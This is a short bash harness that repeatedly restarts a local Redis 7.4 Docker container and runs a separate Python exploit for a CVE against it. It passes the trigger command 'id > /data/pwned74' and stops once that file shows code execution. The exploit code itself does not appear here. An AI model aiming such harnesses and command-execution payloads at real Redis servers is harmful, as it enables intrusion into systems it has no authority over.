#!/bin/bash
# retry_749.sh — recreate container and run exploit until the trigger lands.
set -u
SCRIPT_DIR="$(cd "$(dirname "$0")/.." && pwd)"
TRIGGER="${1:-id > /data/pwned74}"
for i in $(seq 1 40); do
    echo "=== boot $i ==="
    docker rm -f r74 >/dev/null 2>&1
    docker run -d --name r74 -p 16474:6379 redis:7.4 \
        redis-server --requirepass exploitme >/dev/null
    sleep 1
    python3 "$SCRIPT_DIR/exploits/cve_2026_25589_redis749.py" \
        127.0.0.1 16474 exploitme "$TRIGGER"
    if docker exec r74 test -f /data/pwned74 2>/dev/null; then
        echo "=== PWNED on boot $i ==="
        docker exec r74 cat /data/pwned74
        exit 0
    fi
done
echo "=== not pwned after 40 boots ==="
exit 1
